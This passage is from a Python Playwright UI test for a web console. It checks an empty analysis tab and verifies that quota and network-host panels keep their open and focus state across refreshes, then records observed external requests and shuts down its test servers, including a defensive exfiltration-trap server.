                mac_tab = configured_page.locator('#analysis-tabs [data-section="mac"]')
                expect(mac_tab).to_be_visible()
                with configured_page.expect_response(
                    lambda r: "/api/analysis/mac?" in r.url
                ) as mac_response:
                    mac_tab.click()
                assert mac_response.value.status == 200
                expect(configured_page.locator("#analysis-content")).to_contain_text(
                    "No recorded observations in this selection."
                )
                expect(configured_page.locator("#analysis-status")).not_to_contain_text(
                    "Analysis failed"
                )
                report.check("configured_mac_diagnostics_empty_state", True)

                account = configured_page.locator("#accounts .account-card").filter(
                    has_text="synthetic-account"
                )
                quota_details = account.locator(".info")
                quota_details.locator("button").click()
                quota_details.locator("button").focus()
                quota = configured_snapshot["accounts"]["accounts"][0]["subscription_quota"]
                quota["windows"][0]["used_percent"] = 45
                configured_page.locator("#refresh").evaluate("node => node.click()")
                expect(account.locator(".quota-windows")).to_contain_text("45% used")
                expect(quota_details).to_have_attribute("data-pinned", "")
                expect(quota_details.locator(".info-content")).to_be_visible()
                expect(quota_details.locator("button")).to_be_focused()
                hosts = configured_page.locator('#network-details [data-system-key="hosts"]')
                hosts.locator("summary").click()
                hosts.locator("summary").focus()
                configured_network["allowed_hosts"].append(
                    {"host": "example.net", "source": "configured"}
                )
                configured_page.locator("#refresh").evaluate("node => node.click()")
                expect(hosts.locator("summary")).to_have_text("Listed hosts (2)")
                expect(hosts).to_contain_text("example.net")
                expect(hosts).to_have_attribute("open", "")
                expect(hosts.locator("summary")).to_be_focused()
                configured_page.close()
                report.check("system_disclosures_preserve_open_and_focus_on_updates", True)
                browser.close()
        finally:
            report.update(
                external_requests=observed["external_requests"],
                frame_navigations=observed["frame_navigations"],
                popups=observed["popups"],
                console_diagnostics=sorted(set(observed["console"])),
            )
            report.cleanup("stop console server", _stop_console, server, thread)
            report.cleanup("stop exfiltration trap", _stop_trap, trap_server, trap_thread)


if __name__ == "__main__":
    main()
